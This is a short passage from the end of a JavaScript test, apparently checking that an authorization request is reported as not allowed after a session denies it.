    auth.decide(SESSION_ID, pending.requestId, 'deny');
    assert.equal((await result).allowed, false);
  });
});
